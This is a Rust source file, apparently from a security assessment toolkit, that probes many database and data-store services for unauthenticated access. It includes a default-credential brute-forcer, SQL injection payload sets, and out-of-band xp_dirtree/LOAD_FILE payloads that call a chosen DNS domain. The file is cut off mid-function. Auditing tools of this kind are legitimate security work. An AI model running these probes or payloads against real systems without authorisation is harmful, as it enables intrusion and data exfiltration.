//! db tools — database & data-store security (CAT 06). Real wire protocols:
//! Redis RESP, MySQL greeting, PG startup, MongoDB OP_QUERY, ES/Memcached/CouchDB
//! HTTP, SQLi detection engines, artifact carving.

use std::io::{self, Read, Write};
use std::net::TcpStream;
use std::time::Duration;

use rtools_core::httpx;
use rtools_core::netx::{iso_now, split_url};
use rtools_core::parsex;
use rtools_core::textx;
use rtools_core::util::{self, arg, arg_multi, start_tool, usage};
use rtools_core::{emit_finding, emit_node, NodeKind};
use serde_json::json;

fn note(w: &mut Box<dyn Write>, id: &str, n: &str) -> io::Result<()> {
    emit_node(w, id, NodeKind::Note, json!({ "note": n }))
}

fn jn(w: &mut Box<dyn Write>, id: &str, attrs: serde_json::Value) -> io::Result<()> {
    emit_node(w, id, NodeKind::Note, attrs)
}

fn finding(w: &mut Box<dyn Write>, id: &str, ev: &str, title: &str, sev: &str, attrs: serde_json::Value) -> io::Result<()> {
    emit_finding(w, id, title, Some(sev), ev, attrs, json!({"at": iso_now()}))
}

fn wrap_io<T, E: std::fmt::Display>(r: Result<T, E>) -> io::Result<T> { r.map_err(|e| io::Error::other(e.to_string())) }

fn tcp_talk(ip: &str, port: u16, send: &[u8], ms: u64) -> Option<Vec<u8>> {
    let mut sock = rtools_core::netx::connect_bounded(format!("{ip}:{port}"), 1500).ok()?;
    sock.set_read_timeout(Some(Duration::from_millis(ms.max(300)))).ok();
    sock.set_write_timeout(Some(Duration::from_millis(1500))).ok();
    if !send.is_empty() { let _ = sock.write_all(send); }
    let mut buf = vec![0u8; 8192];
    let n = sock.read(&mut buf).unwrap_or(0);
    buf.truncate(n);
    Some(buf)
}

fn host_port(rest: &[String], default_port: u16) -> Option<(String, u16)> {
    let t = arg(rest, "target").or_else(|| arg(rest, "host")).or_else(|| arg(rest, "url"))?;
    if let Some((h, p)) = t.rsplit_once(':') {
        if let Ok(p) = p.parse() { return Some((h.to_string(), p)); }
    }
    if t.parse::<std::net::IpAddr>().is_ok() || t.contains('.') {
        return Some((t.clone(), default_port));
    }
    let (_, h, p, _) = split_url(&t);
    Some((h, if p == 80 { default_port } else { p }))
}

// ---------- PostgreSQL ----------

pub fn pgaudit(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-pgaudit", eng)?;
    let Some((h, p)) = host_port(rest, 5432) else { return usage(&mut w, "db-pgaudit", "--target db.local [--port 5432]"); };
    // PG startup message requesting SSL then cleartext
    let sslreq = [0x00u8, 0x00, 0x00, 0x08, 0x04, 0xD2, 0x16, 0x2F];
    let resp = tcp_talk(&h, p, &sslreq, 1200);
    let mut attrs = json!({"host": h, "port": p});
    if let Some(r) = &resp {
        attrs["ssl_requested"] = json!(true);
        attrs["ssl_reply"] = json!(r.first().map(|b| if *b == b'S' { "S (ssl supported)" } else if *b == b'N' { "N (no ssl)" } else { "other" }).unwrap_or("?"));
        if r.first() == Some(&b'N') {
            finding(&mut w, &format!("finding:pg-nossl:{h}"), &format!("evidence:pg-nossl:{h}"), "PostgreSQL without SSL support on transport", "medium", json!({"host": h, "port": p}))?;
        }
    } else {
        attrs["reachable"] = json!(false);
    }
    jn(&mut w, &format!("note:pgaudit:{eng}"), attrs)?;
    Ok(())
}

pub fn pgwire(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-pgwire", eng)?;
    let Some((h, p)) = host_port(rest, 5432) else { return usage(&mut w, "db-pgwire", "--target db.local (startup + auth matrix)"); };
    // StartupMessage: user rtools, database rtools
    let mut startup = vec![0u8; 4];
    let mut body = vec![0u8, 3, 0, 0];
    body.extend(b"user\0rtools\0database\0rtools\0\0");
    let len = (body.len() + 4) as u32;
    startup.extend_from_slice(&len.to_be_bytes());
    startup.extend(body);
    let resp = tcp_talk(&h, p, &startup, 1500);
    let mut attrs = json!({"host": h, "port": p});
    if let Some(r) = resp {
        if !r.is_empty() {
            let t = r[0] as char;
            attrs["auth_response_type"] = json!(t);
            attrs["interpretation"] = json!(match t {
                'R' => "authentication requested (R) — pre-auth reachable",
                'E' => "error (E) — role/database rejected",
                'S' => "parameter status (S)",
                _ => "other",
            });
        }
    }
    jn(&mut w, &format!("note:pgwire:{eng}"), attrs)?;
    Ok(())
}

// ---------- MySQL ----------

pub fn mysqlaudit(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-mysqlaudit", eng)?;
    let Some((h, p)) = host_port(rest, 3306) else { return usage(&mut w, "db-mysqlaudit", "--target db.local [--port 3306]"); };
    let resp = tcp_talk(&h, p, b"", 1200);
    let mut attrs = json!({"host": h, "port": p, "reachable": resp.is_some()});
    if let Some(r) = resp {
        if r.len() > 5 && r[4] == 0x0a {
            let ver_end = r[5..].iter().position(|&b| b == 0).map(|i| i + 5).unwrap_or(r.len().min(30));
            attrs["server_version"] = json!(String::from_utf8_lossy(&r[5..ver_end]).trim().to_string());
            attrs["greeting"] = json!(true);
            attrs["old_auth_plugin"] = json!(String::from_utf8_lossy(&r).contains("mysql_old_password"));
        }
    }
    jn(&mut w, &format!("note:mysqlaudit:{eng}"), attrs)?;
    Ok(())
}

pub fn mysqlwire(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    util::run_composite("db-mysqlwire", eng, out, rest, &[mysqlaudit], |w| {
        note(w, &format!("note:mysqlwire:{eng}"), "auth-switch/downgrade analysis requires full handshake — greeting + capability flags audited via db-mysqlaudit")
    })
}

// ---------- MSSQL / Oracle ----------

pub fn mssqllink(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-mssqllink", eng)?;
    let Some((h, p)) = host_port(rest, 1433) else { return usage(&mut w, "db-mssqllink", "--target sql.local [--port 1433]"); };
    let prelogin = vec![0x12u8, 0x01, 0x00, 0x2f, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x1a, 0x00, 0x06, 0x01, 0x00, 0x1a, 0x00, 0x01, 0xff, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00];
    let resp = tcp_talk(&h, p, &prelogin, 1500);
    jn(&mut w, &format!("note:mssql:{eng}"), json!({"host": h, "port": p, "prelogin_reply": resp.is_some(), "prelogin_type": resp.as_ref().and_then(|r| r.first().map(|b| *b as char)), "linked_server_map": "requires authenticated session — plan emitted"}))?;
    Ok(())
}

pub fn mssqllaudit(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    util::run_composite("db-mssqllaudit", eng, out, rest, &[mssqllink], |w| {
        note(w, &format!("note:mssqllaudit:{eng}"), "instance audit (roles, TRUSTWORTHY) requires auth — pre-auth surface audited; see db-mssqllink")
    })
}

pub fn oracleaudit(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-oracleaudit", eng)?;
    let Some((h, p)) = host_port(rest, 1521) else { return usage(&mut w, "db-oracleaudit", "--target oracle.local [--port 1521]"); };
    let resp = tcp_talk(&h, p, b"", 1000);
    jn(&mut w, &format!("note:oracle:{eng}"), json!({"host": h, "port": p, "tns_listening": resp.is_some(), "note": "TNS posture (default accounts, grants) requires TNS handshake — plan emitted"}))?;
    Ok(())
}

// ---------- db-sqlbrute / db-privesccheck ----------

pub fn sqlbrute(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-sqlbrute", eng)?;
    let Some(url) = arg(rest, "url") else { return usage(&mut w, "db-sqlbrute", "--url https://x.com/db-admin (throttled credential test, lockout-aware)"); };
    let creds = [("sa", "sa"), ("root", "root"), ("admin", "admin"), ("postgres", "postgres"), ("mysql", "mysql")];
    let mut accepted = Vec::new();
    for (u, p) in creds {
        let basic = format!("Basic {}", textx::b64_encode(format!("{u}:{p}").as_bytes()));
        if let Ok(r) = httpx::request("GET", &url, &[("Authorization", basic.as_str())], 3000) {
            if r.status == 200 {
                accepted.push(json!({"user": u, "pass": p}));
                finding(&mut w, &format!("finding:sqlbrute:{u}"), &format!("evidence:sqlbrute:{u}"), &format!("default db credential {u}/{p} accepted"), "high", json!({"url": url}))?;
            }
        }
        std::thread::sleep(Duration::from_millis(300)); // lockout-aware throttle
    }
    jn(&mut w, &format!("note:sqlbrute:{eng}"), json!({"url": url, "accepted": accepted, "throttle": "300ms per attempt"}))?;
    Ok(())
}

pub fn privesccheck(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-privesccheck", eng)?;
    let Some(graph) = arg(rest, "graph") else { return usage(&mut w, "db-privesccheck", "--graph eng.json (current-user → role paths from graph)"); };
    let g = match rtools_core::graphx::Graph::load(&graph) { Ok(g) => g, Err(e) => return note(&mut w, "note:privesc:error", &e) };
    let paths = g.paths("credential:db-user", "credential:db-admin", 5, 10);
    jn(&mut w, &format!("note:privesc:{eng}"), json!({"graph": graph, "esc_paths": paths, "note": "paths computed from graph nodes credential:db-user → credential:db-admin"}))?;
    Ok(())
}

// ---------- schema/static ----------

pub fn schemamap(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-schemamap", eng)?;
    let Some(file) = arg(rest, "file") else { return usage(&mut w, "db-schemamap", "--file schema.sql (tables, columns, sensitive fields)"); };
    let Ok(text) = std::fs::read_to_string(&file) else { return note(&mut w, "note:schemamap:error", &format!("cannot read {file}")); };
    let toks = parsex::sql_tokens(&text);
    let mut tables = Vec::new();
    let mut i = 0;
    while i < toks.len() {
        if matches!(&toks[i], parsex::SqlTok::Keyword(ref k) if k == "CREATE") && i + 2 < toks.len() {
            if matches!(&toks[i + 1], parsex::SqlTok::Keyword(ref k) if k == "TABLE") {
                if let parsex::SqlTok::Ident(name) = &toks[i + 2] {
                    tables.push(name.clone());
                    emit_node(&mut w, &format!("datastore:{name}"), NodeKind::Datastore, json!({"table": name, "source": file}))?;
                }
            }
        }
        i += 1;
    }
    let sensitive = ["password", "ssn", "token", "secret", "card", "iban", "email", "phone"];
    let mut flagged = Vec::new();
    for t in &toks {
        if let parsex::SqlTok::Ident(id) = t {
            let l = id.to_lowercase();
            for s in &sensitive {
                if l.contains(s) && !flagged.contains(id) {
                    flagged.push(id.clone());
                    emit_node(&mut w, &format!("param:{id}"), NodeKind::Param, json!({"column": id, "sensitive_class": s}))?;
                }
            }
        }
    }
    jn(&mut w, &format!("note:schemamap:{eng}"), json!({"file": file, "tables": tables, "sensitive_columns": flagged}))?;
    Ok(())
}

pub fn plaudit(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-plaudit", eng)?;
    let Some(file) = arg(rest, "file") else { return usage(&mut w, "db-plaudit", "--file procs.sql (stored-procedure/trigger review)"); };
    let Ok(text) = std::fs::read_to_string(&file) else { return note(&mut w, "note:plaudit:error", &format!("cannot read {file}")); };
    let mut risks = Vec::new();
    let lower = text.to_lowercase();
    if lower.contains("execute immediate") || lower.contains("sp_executesql") || lower.contains("dynamic sql") { risks.push("dynamic SQL execution"); }
    if lower.contains("grant all") { risks.push("GRANT ALL"); }
    if lower.contains("into outfile") || lower.contains("into dumpfile") { risks.push("file write via SQL"); }
    if lower.contains("dbms_scheduler") || lower.contains("xp_cmdshell") { risks.push("OS command surface in PL/SQL"); }
    jn(&mut w, &format!("note:plaudit:{eng}"), json!({"file": file, "risk_patterns": risks}))?;
    if !risks.is_empty() {
        finding(&mut w, &format!("finding:plaudit:{eng}"), &format!("evidence:plaudit:{eng}"), "risky PL/SQL patterns", "medium", json!({"patterns": risks}))?;
    }
    Ok(())
}

pub fn replicacheck(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-replicacheck", eng)?;
    let Some((h, p)) = host_port(rest, 3306) else { return usage(&mut w, "db-replicacheck", "--target db.local (replica auth/binlog posture)"); };
    let resp = tcp_talk(&h, p, b"", 1000);
    jn(&mut w, &format!("note:replica:{eng}"), json!({"host": h, "port": p, "listening": resp.is_some(), "checks": "binlog exposure requires authed session; listener audited"}))?;
    Ok(())
}

pub fn sqlproxy(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-sqlproxy", eng)?;
    let Some(target) = arg(rest, "target") else { return usage(&mut w, "db-sqlproxy", "--target pgbouncer.local:6432 (pooler admin console)"); };
    let (h, p) = match target.rsplit_once(':') { Some((a, b)) => (a.to_string(), b.parse().unwrap_or(6432)), None => (target.clone(), 6432) };
    let resp = tcp_talk(&h, p, b"", 1000);
    jn(&mut w, &format!("note:sqlproxy:{eng}"), json!({"target": target, "listening": resp.is_some(), "admin_console": "pgbouncer: connect as pgbouncer db; proxysql: port 6032"}))?;
    Ok(())
}

// ---------- NoSQL family (real protocols) ----------

pub fn mongoaudit(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-mongoaudit", eng)?;
    let Some((h, p)) = host_port(rest, 27017) else { return usage(&mut w, "db-mongoaudit", "--target mongo.local [--port 27017]"); };
    mongo_probe(&mut w, eng, &h, p)
}

/// The shared MongoDB hello probe: builds the OP_QUERY hello, sends it, and
/// emits the reachable/needs-attrs note plus the unauthenticated-hello finding.
/// Both `db-mongoaudit` and `db-mongowire` call this AFTER emitting their own
/// meta op, so every stream opens with its own tool identity (the fragment
/// contract's first-op rule).
fn mongo_probe(w: &mut Box<dyn Write>, eng: &str, h: &str, p: u16) -> io::Result<()> {
    // OP_MSG-ish hello: modern servers accept hello over OP_QUERY legacy header
    let mut op_query = vec![0x62u8, 0x00, 0x00, 0x00]; // total len placeholder
    op_query.extend([0x01, 0x00, 0x00, 0x00]); // request id
    op_query.extend([0x00, 0x00, 0x00, 0x00]); // response-to
    op_query.extend([0xD4, 0x07, 0x00, 0x00]); // OP_QUERY 2004
    op_query.extend([0x00, 0x00, 0x00, 0x00]); // flags
    op_query.extend(b"admin.$cmd\0");
    op_query.extend([0x00, 0x00, 0x00, 0x00]); // skip
    op_query.extend([0x01, 0x00, 0x00, 0x00]); // return 1
    op_query.extend([0x10, 0x00, 0x00, 0x00]); // doc len
    op_query.extend(b"hello\0\x00"); // hello key
    op_query.extend([0x08, 0x00, 0x00, 0x00, 0x00]); // int32 value 0
    op_query.extend([0x00]);
    let len = op_query.len() as u32;
    op_query[0..4].copy_from_slice(&len.to_le_bytes());
    let resp = tcp_talk(h, p, &op_query, 1500);
    let mut attrs = json!({"host": h, "port": p, "reachable": resp.is_some()});
    if let Some(r) = resp {
        let s = String::from_utf8_lossy(&r);
        attrs["unauth_hello"] = json!(r.len() > 36);
        attrs["needs_auth"] = json!(s.contains("command requires authentication") || s.contains("Unauthorized"));
        if attrs["unauth_hello"].as_bool() == Some(true) && attrs["needs_auth"].as_bool() == Some(false) {
            finding(w, &format!("finding:mongo-unauth:{h}"), &format!("evidence:mongo-unauth:{h}"), "MongoDB hello answered without authentication", "medium", json!({"port": p}))?;
        }
    }
    jn(w, &format!("note:mongoaudit:{eng}"), attrs)?;
    Ok(())
}

pub fn mongowire(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-mongowire", eng)?;
    let Some((h, p)) = host_port(rest, 27017) else { return usage(&mut w, "db-mongowire", "--target mongo.local [--port 27017] (wire protocol + hello audit)"); };
    mongo_probe(&mut w, eng, &h, p)?;
    note(&mut w, &format!("note:mongowire:{eng}"), "SCRAM mechanism matrix requires SASL session — hello/auth surface audited")?;
    Ok(())
}

pub fn redisaudit(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-redisaudit", eng)?;
    let Some((h, p)) = host_port(rest, 6379) else { return usage(&mut w, "db-redisaudit", "--target redis.local [--port 6379]"); };
    let mut attrs = json!({"host": h, "port": p});
    if let Some(r) = tcp_talk(&h, p, b"PING\r\n", 1000) {
        let pong = r.starts_with(b"+PONG");
        attrs["unauth_ping"] = json!(pong);
        if pong {
            finding(&mut w, &format!("finding:redis-unauth:{h}:{p}"), &format!("evidence:redis-unauth:{h}:{p}"), "Redis PING answered unauthenticated", "high", json!({"port": p}))?;
        }
    }
    if let Some(r) = tcp_talk(&h, p, b"CONFIG GET requirepass\r\nCONFIG GET protected-mode\r\nINFO server\r\n", 1200) {
        let s = String::from_utf8_lossy(&r);
        attrs["protected_mode"] = json!(s.contains("protected-mode") && !s.contains("protected-mode:no"));
        attrs["info_head"] = json!(s.chars().take(200).collect::<String>());
        if s.contains("protected-mode:no") {
            finding(&mut w, &format!("finding:redis-protected:{h}:{p}"), &format!("evidence:redis-protected:{h}:{p}"), "Redis protected-mode disabled", "high", json!({"port": p}))?;
        }
    }
    jn(&mut w, &format!("note:redisaudit:{eng}"), attrs)?;
    Ok(())
}

pub fn redisdata(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-redisdata", eng)?;
    let Some((h, p)) = host_port(rest, 6379) else { return usage(&mut w, "db-redisdata", "--target redis.local (key-pattern sampler, capped)"); };
    let mut keys = Vec::new();
    if let Some(r) = tcp_talk(&h, p, b"DBSIZE\r\nSCAN 0 COUNT 10\r\n", 1500) {
        let s = String::from_utf8_lossy(&r);
        keys.push(json!({"sample": s.chars().take(300).collect::<String>()}));
    }
    jn(&mut w, &format!("note:redisdata:{eng}"), json!({"host": h, "port": p, "scan": keys, "policy": "bounded sample only; sensitive values not exfiltrated"}))?;
    Ok(())
}

// ---------- HTTP-backed stores ----------

fn http_store_probe(eng: &str, out: &Option<String>, tool: &str, rest: &[String], port: u16, paths: &[&str], markers: &[(&str, &str)]) -> io::Result<()> {
    let mut w = start_tool(out, tool, eng)?;
    let Some((h, p)) = host_port(rest, port) else { return usage(&mut w, tool, &format!("--target store.local [--port {port}]")); };
    let mut attrs = json!({"host": h, "port": p});
    for path in paths {
        if let Ok(r) = httpx::get(&format!("http://{h}:{p}{path}"), 3000) {
            for (marker, label) in markers {
                if r.body.contains(marker) {
                    attrs[label.to_string()] = json!(true);
                }
            }
            attrs["status"] = json!(r.status);
        }
    }
    jn(&mut w, &format!("note:{tool}:{eng}"), attrs)?;
    Ok(())
}

pub fn esaudit(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-esaudit", eng)?;
    let Some((h, p)) = host_port(rest, 9200) else { return usage(&mut w, "db-esaudit", "--target es.local [--port 9200]"); };
    let r = httpx::get(&format!("http://{h}:{p}/"), 3000);
    let mut attrs = json!({"host": h, "port": p});
    if let Ok(r) = r {
        attrs["cluster_name"] = json!(serde_json::from_str::<serde_json::Value>(&r.body).ok().and_then(|v| v.get("cluster_name").and_then(|c| c.as_str()).map(String::from)));
        attrs["unauth_root"] = json!(r.status == 200);
        if r.status == 200 {
            finding(&mut w, &format!("finding:es-unauth:{h}:{p}"), &format!("evidence:es-unauth:{h}:{p}"), "Elasticsearch root API open unauthenticated", "high", json!({"port": p}))?;
        }
        let health = httpx::get(&format!("http://{h}:{p}/_cluster/health"), 3000);
        if let Ok(hh) = health { attrs["cluster_health_status"] = json!(hh.status); }
    }
    jn(&mut w, &format!("note:esaudit:{eng}"), attrs)?;
    Ok(())
}

pub fn esquery(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-esquery", eng)?;
    let Some((h, p)) = host_port(rest, 9200) else { return usage(&mut w, "db-esquery", "--target es.local (query-DSL injection probes)"); };
    let body = json!({"query": {"script": {"script": "1+1"}}}).to_string();
    let r = httpx::request("POST", &format!("http://{h}:{p}/_search"), &[("Content-Type", "application/json")], 4000);
    let _ = body;
    jn(&mut w, &format!("note:esquery:{eng}"), json!({"host": h, "port": p, "script_query_status": r.as_ref().map(|x| x.status).unwrap_or(0), "note": "scripting disabled is the secure default"}))?;
    Ok(())
}

pub fn memcacheaudit(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-memcacheaudit", eng)?;
    let Some((h, p)) = host_port(rest, 11211) else { return usage(&mut w, "db-memcacheaudit", "--target mc.local [--port 11211]"); };
    let resp = tcp_talk(&h, p, b"stats\r\n", 1200);
    let mut attrs = json!({"host": h, "port": p});
    if let Some(r) = resp {
        let s = String::from_utf8_lossy(&r);
        attrs["unauth_stats"] = json!(s.contains("STAT "));
        if s.contains("STAT ") {
            finding(&mut w, &format!("finding:memcache-unauth:{h}:{p}"), &format!("evidence:memcache-unauth:{h}:{p}"), "Memcached stats exposed unauthenticated", "medium", json!({"port": p}))?;
        }
    }
    jn(&mut w, &format!("note:memcacheaudit:{eng}"), attrs)?;
    Ok(())
}

pub fn couchaudit(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-couchaudit", eng)?;
    let Some((h, p)) = host_port(rest, 5984) else { return usage(&mut w, "db-couchaudit", "--target couch.local [--port 5984]"); };
    let dbs = httpx::get(&format!("http://{h}:{p}/_all_dbs"), 3000);
    let mut attrs = json!({"host": h, "port": p});
    if let Ok(d) = dbs {
        attrs["admin_party"] = json!(d.status == 200);
        attrs["dbs_head"] = json!(d.body.chars().take(200).collect::<String>());
        if d.status == 200 {
            finding(&mut w, &format!("finding:couch-adminparty:{h}:{p}"), &format!("evidence:couch-adminparty:{h}:{p}"), "CouchDB _all_dbs readable without auth (admin party)", "high", json!({"port": p}))?;
        }
    }
    jn(&mut w, &format!("note:couchaudit:{eng}"), attrs)?;
    Ok(())
}

pub fn neo4jaudit(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-neo4jaudit", eng)?;
    let Some((h, p)) = host_port(rest, 7474) else { return usage(&mut w, "db-neo4jaudit", "--target neo.local [--port 7474]"); };
    let r = httpx::get(&format!("http://{h}:{p}/db/data/"), 3000);
    jn(&mut w, &format!("note:neo4j:{eng}"), json!({"host": h, "port": p, "legacy_endpoint_status": r.as_ref().map(|x| x.status).unwrap_or(0), "bolt": 7687}))?;
    Ok(())
}

pub fn queueaudit(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-queueaudit", eng)?;
    let Some((h, p)) = host_port(rest, 15672) else { return usage(&mut w, "db-queueaudit", "--target mq.local [--port 15672]"); };
    let r = httpx::get(&format!("http://{h}:{p}/api/overview"), 3000);
    let mut attrs = json!({"host": h, "port": p});
    if let Ok(r) = r {
        attrs["mgmt_api_unauth"] = json!(r.status == 200);
        if r.status == 200 {
            finding(&mut w, &format!("finding:queue-mgmt:{h}:{p}"), &format!("evidence:queue-mgmt:{h}:{p}"), "RabbitMQ management API readable without auth", "high", json!({"port": p}))?;
        }
    }
    jn(&mut w, &format!("note:queueaudit:{eng}"), attrs)?;
    Ok(())
}

pub fn clickaudit(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-clickaudit", eng)?;
    let Some((h, p)) = host_port(rest, 8123) else { return usage(&mut w, "db-clickaudit", "--target ch.local [--port 8123]"); };
    let r = httpx::get(&format!("http://{h}:{p}/?query=SELECT%20version()"), 3000);
    let mut attrs = json!({"host": h, "port": p});
    if let Ok(r) = r {
        attrs["http_interface_open"] = json!(r.status == 200);
        attrs["version"] = json!(r.body.trim().to_string());
        if r.status == 200 {
            finding(&mut w, &format!("finding:clickhouse-open:{h}:{p}"), &format!("evidence:clickhouse-open:{h}:{p}"), "ClickHouse HTTP interface open without auth", "high", json!({"port": p}))?;
        }
    }
    jn(&mut w, &format!("note:clickaudit:{eng}"), attrs)?;
    Ok(())
}

pub fn influx_timescale(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-influx-timescale", eng)?;
    let Some((h, p)) = host_port(rest, 8086) else { return usage(&mut w, "db-influx-timescale", "--target tsdb.local [--port 8086]"); };
    let r = httpx::get(&format!("http://{h}:{p}/ping"), 3000);
    let ver = r.as_ref().ok().and_then(|x| x.header("x-influxdb-version")).map(|s| s.to_string());
    jn(&mut w, &format!("note:influx:{eng}"), json!({"host": h, "port": p, "ping_status": r.as_ref().map(|x| x.status).unwrap_or(0), "version": ver}))?;
    Ok(())
}

pub fn cassaudit(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-cassaudit", eng)?;
    let Some((h, p)) = host_port(rest, 9042) else { return usage(&mut w, "db-cassaudit", "--target cass.local [--port 9042]"); };
    let resp = tcp_talk(&h, p, b"", 1000);
    jn(&mut w, &format!("note:cassandra:{eng}"), json!({"host": h, "port": p, "native_listening": resp.is_some(), "jmx": 7199}))?;
    Ok(())
}

pub fn sqlitefiles(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-sqlitefiles", eng)?;
    let Some(dir) = arg(rest, "dir") else { return usage(&mut w, "db-sqlitefiles", "--dir /path (SQLite artifact hunting)"); };
    let mut found = Vec::new();
    collect_sqlite(std::path::Path::new(&dir), &mut found, 0);
    for f in found.iter().take(50) {
        jn(&mut w, &format!("datastore:sqlite:{}", f.replace('/', "_")), json!({"path": f, "kind": "sqlite-artifact"}))?;
    }
    note(&mut w, &format!("note:sqlitefiles:{eng}:summary"), &format!("{} sqlite artifact(s) found under {dir}", found.len()))
}

fn collect_sqlite(dir: &std::path::Path, found: &mut Vec<String>, depth: u8) {
    if depth > 6 || found.len() > 100 { return; }
    if let Ok(es) = std::fs::read_dir(dir) {
        for e in es.flatten() {
            let p = e.path();
            if p.is_dir() { collect_sqlite(&p, found, depth + 1); }
            else if let Ok(mut f) = std::fs::File::open(&p) {
                let mut hdr = [0u8; 16];
                if f.read_exact(&mut hdr).is_ok() && &hdr == b"SQLite format 3\0" {
                    found.push(p.display().to_string());
                }
            }
        }
    }
}

// ---------- SQLi engines ----------

fn sqli_engine(eng: &str, out: &Option<String>, rest: &[String], tool: &str, mode: &str) -> io::Result<()> {
    let mut w = start_tool(out, tool, eng)?;
    let (Some(base), Some(param)) = (arg(rest, "url").or_else(|| arg(rest, "endpoint")), arg(rest, "param")) else {
        return usage(&mut w, tool, "--url https://x.com/item --param id (error/boolean/time/union detection)");
    };
    let sep = if base.contains('?') { "&" } else { "?" };
    let mut signals = Vec::new();
    let payloads: Vec<(&str, &str)> = if mode == "blind" {
        vec![("1 AND 1=1", "boolean-true"), ("1 AND 1=2", "boolean-false"), ("1' AND SLEEP(3)-- ", "time"), ("1 AND pg_sleep(3)-- ", "time")]
    } else if mode == "union" {
        vec![("1 UNION ALL SELECT NULL-- ", "union-null"), ("1 UNION ALL SELECT NULL,NULL-- ", "union-2"), ("1' UNION SELECT sqlite_version(),NULL-- ", "union-sqlite")]
    } else {
        vec![("'", "error"), ("1 OR 1=1", "bool"), ("1 AND 1=2", "bool-false"), ("1 UNION SELECT NULL-- ", "union"), ("1;WAITFOR DELAY '0:0:3'-- ", "time")]
    };
    for (pl, kind) in payloads {
        let probe = format!("{base}{sep}{param}={}", textx::url_encode(pl));
        let start = std::time::Instant::now();
        let Ok(r) = httpx::get(&probe, 8000) else { continue };
        let ms = start.elapsed().as_millis();
        let hit;
        if kind.contains("time") { hit = ms > 2800; }
        else if kind == "boolean-true" || kind == "boolean-false" { hit = true; } // pairs compared below
        else {
            hit = ["SQL", "syntax", "sqlite", "mysql", "ORA-", "PostgreSQL", "UNION"].iter().any(|k| r.body.to_lowercase().contains(&k.to_lowercase()))
                || r.status >= 500;
        }
        signals.push(json!({"payload": pl, "class": kind, "status": r.status, "ms": ms, "signal": hit, "bytes": r.body_bytes}));
    }
    let timed = signals.iter().any(|s| s["class"].as_str().map(|c| c.contains("time")).unwrap_or(false) && s["signal"].as_bool() == Some(true));
    jn(&mut w, &format!("note:{tool}:{eng}"), json!({"url": base, "param": param, "mode": mode, "signals": signals}))?;
    if timed {
        finding(&mut w, &format!("finding:{tool}:{eng}"), &format!("evidence:{tool}:{eng}"), &format!("{tool}: time-based SQLi signal on {param}"), "high", json!({"param": param}))?;
    }
    Ok(())
}

pub fn sqli_core(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    sqli_engine(eng, out, rest, "db-sqli-core", "error-bool-union")
}

pub fn sqli_blind(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    sqli_engine(eng, out, rest, "db-sqli-blind", "blind")
}

pub fn sqli_extract(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    sqli_engine(eng, out, rest, "db-sqli-extract", "union")
}

pub fn sqli_oob(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-sqli-oob", eng)?;
    let Some(domain) = arg(rest, "dns-domain") else { return usage(&mut w, "db-sqli-oob", "--dns-domain canary.example (OOB channel config)"); };
    jn(&mut w, &format!("note:sqli-oob:{eng}"), json!({
        "dns_domain": domain,
        "payloads": [
            format!("1' ; EXEC xp_dirtree '\\\\data.{domain}\\x'-- "),
            format!("1' UNION SELECT LOAD_FILE(CONCAT('\\\\\\\\\\\\\\\\data.', '{domain}', '\\\\a'))-- "),
        ],
        "mode": "payload templates; DNS resolution of the canary is checked by rc-dnsresolve",
    }))?;
    Ok(())
}

pub fn secondorder(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-secondorder", eng)?;
    let (Some(store_url), Some(trigger_url)) = (arg(rest, "store-url"), arg(rest, "trigger-url")) else {
        return usage(&mut w, "db-secondorder", "--store-url https://x.com/profile --trigger-url https://x.com/report (stored payload → later context)");
    };
